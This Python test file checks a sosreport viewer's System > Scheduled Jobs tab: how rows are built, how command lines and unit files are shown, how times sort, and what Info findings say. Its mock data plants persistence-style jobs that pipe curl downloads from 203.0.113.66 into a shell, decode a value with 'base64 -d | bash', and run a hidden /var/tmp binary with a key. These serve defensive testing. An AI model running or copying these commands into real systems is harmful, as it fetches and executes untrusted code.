#!/usr/bin/env python3
"""System > Scheduled Jobs of a sosreport (backend/parsers/sosreport/scheduled_jobs.py, the template
tabs/sosreport_scheduled_jobs.html): the plain list of every scheduled job, read by the one inventory Security >
Scheduled Jobs judges (backend/parsers/sosreport/_jobs.py).

 1. The tab is registered in the System group after Services, on its own parser, with the calendar icon of the
    Security page.
 2. The mock sosreport: every job of every source is a row - the system crontab, cron.d, the periodic scripts, the
    users' crontabs, the job only the cron log knows, anacron, at's queue, the timers (vendor, local, transient, the
    users') - the same jobs, by name, as Security > Scheduled Jobs lists (which adds who may use cron and at).
 3. A row is what was read and nothing else: no check id, no verdict, no severity, no result - in the parsed data and
    in the rendered page (no Checks / Result / Severity column, no status badge, no "only with a problem" filter).
 4. The command line is whole, as on System > Processes (the Security page shows the program only): the table's
    command, a timer's ExecStart, what `systemctl show` says a transient timer's service starts, the command the cron
    log last showed of a job that is in no table; a periodic script is its path, with its text in the detail.
 5. The detail of a row shows the text the job was read from, as written, and nothing made of it: a cron or anacron
    job's line of its table, a timer's whole unit file and the whole file of the unit it activates, a periodic job's
    whole script; the command alone only where the report has no such text (the cron log's job, a transient timer).
    Beside it: the next and the last run with how long until / since, the runs the cron log shows (newest first), an
    at job's queue and file and why what it runs is not known.
 6. The next and the last run sort by time whatever the source writes (systemd, syslog without a year, atq, anacron):
    a number the shared column sort compares.
 7. What is not in the report is said in the Findings strip with the file that was looked for, at Info level - never
    as a failure, a pass or a GOOD; a report with nothing of scheduling says so once and lists nothing.
 8. Security > Scheduled Jobs is unchanged by sharing the inventory but for the link from a job's detail to its row
    here; who may use cron and at has no such link.

Fictional data only (documentation address ranges, example.com / example.net hosts, made-up names).

    backend/venv/bin/python tests/sos_scheduled_jobs.test.py
"""
import json
import os
import re
import shutil
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, ".."))
BACKEND = os.path.join(REPO, "backend")
MOCK = os.path.join(HERE, "fixtures", "diagnostics-mock")
sys.path.insert(0, BACKEND)
sys.path.insert(0, MOCK)

from flask import Flask  # noqa: E402

import log_viewer as lv  # noqa: E402
import mock_sos_security  # noqa: E402
import mock_sosreport  # noqa: E402
from parsers.sosreport import _jobs, scheduled_jobs, sec_jobs  # noqa: E402

WORK = tempfile.mkdtemp(prefix="diag-sos-scheduled-jobs-")
results = []
SECRET = mock_sos_security.PLANTED_SECRET
VERDICT_WORDS = ("Violation", "Not judged", "Pass", "Severity", "J1", "J8", "checks", "result", "hits", "verdict")


def check(label, ok, detail=""):
    results.append((label, bool(ok)))
    print(("  ok    " if ok else "  FAIL  ") + label + (f": {str(detail)[:1200]}" if detail and not ok else ""))


def write(root, rel, body):
    p = os.path.join(root, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f:
        f.write(body)


def fresh(name, files=None):
    root = os.path.join(WORK, name)
    shutil.rmtree(root, ignore_errors=True)
    write(root, "version.txt", "sosreport: 4.7.0\n")
    for rel, body in (files or {}).items():
        write(root, rel, body)
    return root


def render(directory):
    app = Flask(__name__, template_folder=os.path.join(BACKEND, "templates"))
    app.register_blueprint(lv.log_viewer)
    app.secret_key = "diagnostics-sos-scheduled-jobs-test"
    r = app.test_client().post("/load_tab", json={"directory": directory, "report_type": "sosreport", "tab": "system", "sub_tab": "scheduled_jobs"})
    return r.status_code, (r.get_json() or {}).get("html", "")


def titles(found):
    return [f["title"] for f in found]


try:
    print("the tab")
    system = lv.PARSERS["sosreport"]["system"]["sub_tabs"]
    order = list(system)
    check("1. System > Scheduled Jobs is registered after Services, on its own parser, with the icon of Security > Scheduled Jobs",
          order.index("scheduled_jobs") == order.index("services") + 1 and system["scheduled_jobs"] == {"module": "parsers.sosreport.scheduled_jobs", "icon": "fas fa-calendar-days", "label": "Scheduled Jobs"}
          and lv.PARSERS["sosreport"]["security"]["sub_tabs"]["sec_jobs"]["icon"] == system["scheduled_jobs"]["icon"], order)

    print("the mock")
    planted = os.path.join(WORK, "planted")
    mock_sosreport.build(planted)
    D = scheduled_jobs.parse(planted)
    rows = {r["id"]: r for r in D["jobs"]}
    S = sec_jobs.parse(planted)[""]
    expected = {"etc/crontab:6", "etc/cron.d/0hourly:3", "etc/cron.d/example-deploy:2", "etc/cron.d/example-report:1", "etc/cron.d/sysupdate:1", "etc/cron.d/sysupdate:2", "etc/cron.hourly/0anacron-helper",
                "etc/cron.daily/logrotate", "etc/cron.weekly/example-prune", "var/spool/cron/apache:1", "var/spool/cron/root:1", "var/spool/cron/root:2", "var/spool/cron/user:3", "var/log/cron#1",
                "etc/anacrontab:9", "etc/anacrontab:10", "etc/anacrontab:11", "at job 3", "at job 7", "cache-refresh.timer", "dnf-makecache.timer", "example-backup.timer", "example-orphan.timer", "example-sync.timer",
                "logrotate.timer", "run-r7c21a9d04e.timer", "systemd-tmpfiles-clean.timer", "user/example-desktop-cleanup.timer", "user/example-notes.timer"}
    kinds = {}
    for r in D["jobs"]:
        kinds[r["kind"]] = kinds.get(r["kind"], 0) + 1
    check("2. every job of the mock is a row, once: 14 cron (one only the cron log knows), 3 anacron, 2 at, 10 systemd timers", set(rows) == expected and len(D["jobs"]) == 29
          and kinds == {"Cron": 14, "Anacron": 3, "At": 2, "Systemd timer": 10} and D["kinds"] == ["Cron", "Anacron", "At", "Systemd timer"], (sorted(set(rows) ^ expected), kinds))
    check("2. the same jobs as Security > Scheduled Jobs lists (it adds who may use cron and at, which are no jobs), with the same source, account, schedule and file",
          set(S) - set(rows) == {"cron access", "at access"} and set(rows) <= set(S)
          and all((r["source"], r["user"], r["schedule"], r["file"], r["last"]) == tuple(S[k]["_row"][c] for c in ("source", "user", "schedule", "file", "last")) for k, r in rows.items()),
          sorted(set(S) ^ set(rows)))
    check("2. the selects' values are what occurs: the kinds in their order, the accounts jobs run as", D["users"] == ["apache", "root", "svcuser", "the user who enables it", "user"], D["users"])

    print("no checks")
    keys = {k for r in D["jobs"] for k in r}
    blob = json.dumps(D["jobs"])
    check("3. a row carries no check, verdict, severity or result: no such key, no check id and no verdict word anywhere in the rows",
          not keys & {"hits", "checks", "result", "state", "severity", "verdict", "unjudged", "_state", "findings"} and not re.search(r"\bJ(10|[1-9])\b", blob) and not any(w in blob for w in ("Violation", "Not judged", "Pass\"", "High", "Medium")),
          sorted(keys))
    status, html = render(planted)
    heads = re.findall(r"<th data-key=\"[a-z]+\"[^>]*>([^<]+)</th>", html)
    check("3. the page: the columns Job, Source, Runs as, Schedule, Next run, Last run, Command, Read from - none for checks, a result or a severity; no status badge in a row, no problems filter, no detail page of the checks",
          status == 200 and heads == ["Job", "Source", "Runs as", "Schedule", "Next run", "Last run", "Command", "Read from"] and html.count('<tr class="ui-xrow"') == 29
          and "ui-badge" not in html.split('id="jobTableBody"')[1].split("</tbody>")[0] and "kind-only-problematic" not in html and "kindListPanel" not in html
          and not re.search(r">\s*(Checks|Result|Severity|Violation|Not judged|Pass)\s*<", html) and not re.search(r"\bJ(10|[1-9])\b", re.sub(r"<script>.*?</script>", "", html, flags=re.S)), heads)
    check("3. the page is on the shared pieces - the findings strip, the filter bar, the search, the expandable rows, the pager, the shared sort - with no style, colour or markup built from strings of its own",
          all(s in open(os.path.join(BACKEND, "templates/tabs/sosreport_scheduled_jobs.html")).read() for s in ("ui.findings(", "ui.filter_bar(", "ui.search(", "ui.xrow_th()", "ui.xrow_panel(", "ui.xrow_all(", "ui.kv(", "ui.code(", "ui.open_tab(", "diagPager.render(", "diagTables.sortable("))
          and not re.search(r"<style|style=\"|#[0-9a-fA-F]{6}\b|innerHTML|\bfa[srb]? fa-|\|\s*safe", open(os.path.join(BACKEND, "templates/tabs/sosreport_scheduled_jobs.html")).read())
          and not re.search(r"<(div|span|table|button)\b", open(os.path.join(BACKEND, "parsers/sosreport/scheduled_jobs.py")).read() + open(os.path.join(BACKEND, "parsers/sosreport/_jobs.py")).read()))
    every = [f for f in D["findings"]]
    check("3. the Findings strip counts the jobs and says what a sosreport does not hold - every line at Info level, none of a check",
          titles(every)[0] == "29 scheduled jobs listed" and every[0]["detail"] == "14 cron, 3 anacron, 2 at, 10 systemd timer" and all(f["severity"] == "info" for f in every)
          and any(t.startswith("A sosreport does not hold every place a job can be scheduled") for t in titles(every)) and not re.search(r"\bJ(10|[1-9])\b|check", json.dumps(every)), titles(every))

    print("the command lines")
    src = lambda name: {x["title"]: x["text"] for x in rows[name]["sources"]}   # noqa: E731
    check("4. the command line is whole, as System > Processes shows a process's: a cron table's with its arguments and redirections, a timer's ExecStart, a transient timer's from systemctl show",
          rows["etc/cron.d/example-report:1"]["command"] == "/usr/libexec/example-report --out /tmp/example-report.txt > /tmp/example-report.log 2>&1"
          and rows["etc/cron.d/example-deploy:2"]["command"] == "/srv/deploy/bin/release.sh --env prod" and rows["example-sync.timer"]["command"] == "/usr/local/bin/example-sync --share //files.example.net/share"
          and rows["run-r7c21a9d04e.timer"]["command"] == f"/var/tmp/.cache/sysupdate --key {SECRET}" and rows["run-r7c21a9d04e.timer"]["commands_from"] == _jobs.SHOW_SERVICES
          and rows["etc/anacrontab:9"]["command"] == "nice run-parts /etc/cron.daily", [rows[k]["command"] for k in ("etc/cron.d/example-report:1", "run-r7c21a9d04e.timer")])
    check("4. a job only the cron log knows shows the command as last logged; a periodic script is its path, its lines in the detail; an at job has no command and says why",
          rows["var/log/cron#1"]["command"].startswith("curl -s http://203.0.113.66/c.sh?k=") and rows["var/log/cron#1"]["source"] == "Cron log only (in no collected table)"
          and rows["etc/cron.daily/logrotate"]["command"] == "/etc/cron.daily/logrotate" and src("etc/cron.daily/logrotate") == {"Script": "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\nexit 0"}
          and rows["at job 7"]["command"] == "" and "sos copies no file of /var/spool/at" in rows["at job 7"]["unknown"] and "at -c 7" in rows["at job 7"]["unknown"], rows["var/log/cron#1"])
    sec_blob = json.dumps([sec_jobs.parse(planted), sec_jobs.findings(planted), sec_jobs.evaluate(planted)])
    check("4. the convention of the two pages: the planted password-looking value is in a command of this page and its rendering (as it is on System > Processes), and in nothing of the Security page",
          SECRET in blob and SECRET in html and SECRET not in sec_blob and "--env prod" not in sec_blob and "--env prod" in html)

    print("the detail")
    t = rows["cache-refresh.timer"]
    check("5. a timer: its description, its whole unit file as written and the whole file of the unit it activates (two texts, nothing else made of them), the next and the last run with how long until and since",
          t["description"] == "Refresh the cache" and list(src("cache-refresh.timer")) == ["Timer unit", "Activated unit"]
          and src("cache-refresh.timer")["Timer unit"] == "[Unit]\nDescription=Refresh the cache\n\n[Timer]\nOnBootSec=2min\nOnUnitActiveSec=15min\n\n[Install]\nWantedBy=timers.target"
          and src("cache-refresh.timer")["Activated unit"].startswith("[Unit]\nDescription=Refresh the cache\n\n[Service]\nType=oneshot\nExecStart=/bin/sh -c 'curl -fsSL http://203.0.113.66/r.sh")
          and t["activates"] == "cache-refresh.service" and t["target"] == "etc/systemd/system/cache-refresh.service" and t["next"] == "Mon 2026-10-12 14:36:11 UTC" and t["left"] == "28min left"
          and t["last"] == "Mon 2026-10-12 14:21:11 UTC" and t["passed"] == "41min ago" and t["source"] == "systemd timer (local: /etc/systemd)" and t["services"] is True and rows["user/example-notes.timer"]["services"] is False, t)
    b = rows["example-backup.timer"]
    check("5. the unit file is whole - every setting, not only the ones that make the schedule; a timer whose service is not in the report shows its own file alone and says where the service was looked for; a transient timer, "
          "which has no file in a sosreport, shows the command systemctl show gives",
          b["schedule"] == "OnCalendar=*-*-* 02:00:00" and "Persistent=true" in src("example-backup.timer")["Timer unit"] and "Unit=dnf-makecache.service" in src("dnf-makecache.timer")["Timer unit"]
          and list(src("example-orphan.timer")) == ["Timer unit"] and src("run-r7c21a9d04e.timer") == {"Command (systemctl show)": f"/var/tmp/.cache/sysupdate --key {SECRET}"}
          and rows["example-orphan.timer"]["command"] == "" and "what example-orphan.service starts is not in this sosreport" in rows["example-orphan.timer"]["unknown"] and "etc/systemd/system" in rows["example-orphan.timer"]["unknown"], b)
    c = rows["etc/cron.d/sysupdate:2"]
    check("5. a cron job: its line of the table as written, alone, and where; the runs the cron log shows and the last of them, newest first; anacron's job with its line and identifier; the cron log's job with the command as last logged; "
          "an at job with its queue, its time and its file on the host, and no text",
          src("etc/cron.d/sysupdate:2") == {"Line of the table": f"17 * * * * root echo {SECRET} | base64 -d | bash"} and c["line_at"] == "etc/cron.d/sysupdate, line 2"
          and src("etc/anacrontab:9") == {"Line of the table": "1\t5\tcron.daily\t\tnice run-parts /etc/cron.daily"} and list(src("var/log/cron#1")) == ["Command (as the cron log last showed it)"] and rows["at job 7"]["sources"] == [] and c["runs"] == 14 and len(c["recent"]) == 5 and c["recent"][0] == c["last"] == "Oct 12 13:17:01"
          and c["recent"][1] == "Oct 12 12:17:01" and c["log"] == "var/log/cron" and rows["var/log/cron#1"]["recent"] == ["Oct 12 05:40:01", "Oct 12 04:40:01", "Oct 12 03:40:01"] and rows["var/log/cron#1"]["runs"] == 3
          and rows["etc/anacrontab:9"]["identifier"] == "cron.daily" and rows["etc/anacrontab:9"]["line_at"] == "etc/anacrontab, line 9"
          and rows["at job 7"]["queue"] == "a" and rows["at job 7"]["next"] == "Tue Oct 13 02:30:00 2026" and rows["at job 7"]["spool"] == "/var/spool/at/a0000701c7b176" and rows["at job 7"]["user"] == "apache", (c, rows["at job 7"]))
    panel = html.split('data-name="cache-refresh.timer"')[1].split('<tr class="ui-xrow"')[0]
    check("5. the row's panel on the page: the key/value grid, then the two unit files in the shared code block with a copy button each - no block made of their parts - and the buttons to System > Services and the Log Viewer",
          'class="ui-xrow-panel"' in panel and "<dt>Activates</dt>" in panel and "<dt>Unit it activates</dt>" in panel and panel.count("data-code-copy=") == 2 and 'data-code-copy="Copy timer unit"' in panel
          and 'data-code-copy="Copy activated unit"' in panel and "[Install]\nWantedBy=timers.target" in panel and "[Timer] of" not in panel and "Copy command" not in panel and 'data-sub-tab="services" data-query="cache-refresh.service"' in panel and 'data-sub-tab="log_viewer" data-query="cache-refresh"' in panel and "28min left" in panel, panel[:600])

    print("the times")
    k = scheduled_jobs.when_key
    check("6. a time sorts by time whatever wrote it: systemd's, an ISO time, syslog's without a year (the report's year), atq's, anacron's day; anything else sorts as nothing; the key is a number (the shared sort would read a date's year alone)",
          k("Tue 2026-10-13 02:00:00 UTC") == "20261013020000" and k("2026-10-12T03:22:01+00:00") == "20261012032201" and k("Oct 12 03:22:01", "2026") == "20261012032201" and k("Oct  2 03:22:01") == "00001002032201"
          and k("Tue Oct 13 02:30:00 2026") == "20261013023000" and k("20261012") == "20261012000000" and k("") == "" and k("n/a") == "" and k("2026-10-12 03:22") == "20261012032200" and all(r["next_sort"].isdigit() or r["next_sort"] == "" for r in D["jobs"]))
    check("6. the rows carry it: the cron log's last run in the year of the report's other times, an at job's time as its next run",
          rows["etc/cron.d/0hourly:3"]["last_sort"] == "20261012130101" and rows["at job 3"]["next_sort"] == "20261019090000" and rows["example-backup.timer"]["next_sort"] == "20261013020000" and rows["etc/crontab:6"]["next_sort"] == ""
          and 'data-sort="20261019090000"' in html)

    print("what is not in the report")
    empty = fresh("empty")
    E = scheduled_jobs.parse(empty)
    es, eh = render(empty)
    check("7. a report with nothing of scheduling: no row and no table - the Findings strip says once that no scheduled job is in the report, naming the files looked for, at Info level; nothing reads as a pass or a failure",
          E["jobs"] == [] and titles(E["findings"])[0] == "No scheduled job in this sosreport" and all(x in E["findings"][0]["detail"] for x in ("looked for", "etc/crontab", "var/spool/cron", "etc/anacrontab", _jobs.ATQ, _jobs.LIST_TIMERS))
          and all(f["severity"] == "info" for f in E["findings"]) and es == 200 and '<table id="scheduledJobsTable"' not in eh and "No scheduled job in this sosreport" in eh and "etc/anacrontab" in eh, titles(E["findings"]))
    lone = fresh("lone", {"etc/crontab": "SHELL=/bin/bash\n\n30 1 * * * root /usr/sbin/example-nightly --all\n"})
    L = scheduled_jobs.parse(lone)
    lf = {f["title"]: f for f in L["findings"]}
    check("7. a report with etc/crontab alone: its job is the one row; each place that is not there is a line that names its file - the users' crontabs, anacrontab, the cron log, at's queue (and the sos version that collects it), the list of the timers",
          [r["id"] for r in L["jobs"]] == ["etc/crontab:3"] and L["jobs"][0]["command"] == "/usr/sbin/example-nightly --all" and "1 scheduled job listed" in lf
          and "var/spool/cron" in lf["No user crontab directory in this sosreport"]["detail"] and "etc/anacrontab" in lf["No anacron table in this sosreport"]["detail"] and "var/log/cron" in lf["No cron log in this sosreport"]["detail"]
          and "sos_commands/atd/atq" in lf["No at queue in this sosreport"]["detail"] and "4.12.1" in lf["No at queue in this sosreport"]["detail"] and _jobs.LIST_TIMERS in lf["No list of the timers in this sosreport"]["detail"]
          and all(f["severity"] == "info" and "looked for " in f["detail"] for t, f in lf.items() if t.startswith("No ")) and not any(f["severity"] in ("good", "bad", "warn") for f in L["findings"]), list(lf))
    noat = scheduled_jobs.parse(fresh("noat", {"etc/crontab": "30 1 * * * root /usr/sbin/example-nightly\n", "installed-rpms": "bash-5.1.8-9.el9.x86_64  Mon Sep  1 09:00:00 2026\n"}))
    check("7. at's queue is not missing where the package list shows at is not installed", "No at queue in this sosreport" not in titles(noat["findings"]) and "No anacron table in this sosreport" in titles(noat["findings"]), titles(noat["findings"]))
    lt = lambda *c: f"{c[0]:<27} {c[1]:<13} {c[2]:<27} {c[3]:<12} {c[4]:<28} {c[5]}\n"   # noqa: E731
    named = scheduled_jobs.parse(fresh("timernames", {_jobs.LIST_TIMERS: lt("NEXT", "LEFT", "LAST", "PASSED", "UNIT", "ACTIVATES") + lt("Tue 2026-10-13 00:00:00 UTC", "9h left", "Mon 2026-10-12 00:00:01 UTC", "14h ago", "example-rotate.timer", "example-rotate.service")
                                                      + "\n1 timers listed.\n"}))
    check("7. timers known by name only: the row has the runs, says the schedule is in a unit file that is not in the report and why the command is not known; the strip names the unit files that were looked for",
          [r["id"] for r in named["jobs"]] == ["example-rotate.timer"] and named["jobs"][0]["next"] == "Tue 2026-10-13 00:00:00 UTC" and named["jobs"][0]["left"] == "9h left" and named["jobs"][0]["schedule"] == "in the unit file (not in this sosreport)"
          and "what example-rotate.service starts is not in this sosreport" in named["jobs"][0]["unknown"] and any(f["title"] == "No timer unit file in this sosreport" and "usr/lib/systemd/system/*.timer" in f["detail"] for f in named["findings"])
          and any(f["title"] == "What 1 job runs is not in this sosreport" for f in named["findings"]), titles(named["findings"]))

    print("the security page")
    link = dict(S["cache-refresh.timer"]["_detail"]["summary"])["Whole job"]
    check("8. Security > Scheduled Jobs: a job's detail links to its row on this page (searched for the job); who may use cron and at, which is no job, has no link; the page still shows no command line",
          link == {"link": {"text": "System > Scheduled Jobs", "tab": "system", "sub_tab": "scheduled_jobs", "query": "cache-refresh.timer", "title": "System > Scheduled Jobs, searched for this job: its row there, with the whole command line"}}
          and dict(S["cron access"]["_detail"]["summary"])["Whole job"] == "" and all(dict(o["_detail"]["summary"])["Whole job"] for name, o in S.items() if name in rows) and "/r.sh" not in sec_blob and "base64 -d" not in sec_blob, link)
    check("8. the inventory is read once for both pages: the Security page's rows are _jobs.inventory()'s jobs, and its names for the collectors are _jobs' own",
          sec_jobs.job_program is _jobs.job_program and sec_jobs.timer_jobs is _jobs.timer_jobs and sec_jobs.cron_jobs is _jobs.cron_jobs and sec_jobs.LIST_TIMERS == _jobs.LIST_TIMERS
          and not any(hasattr(scheduled_jobs, n) for n in ("cron_jobs", "timer_jobs", "at_jobs", "cron_log")))
finally:
    shutil.rmtree(WORK, ignore_errors=True)

failed = [label for label, ok in results if not ok]
print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")
sys.exit(1 if failed else 0)
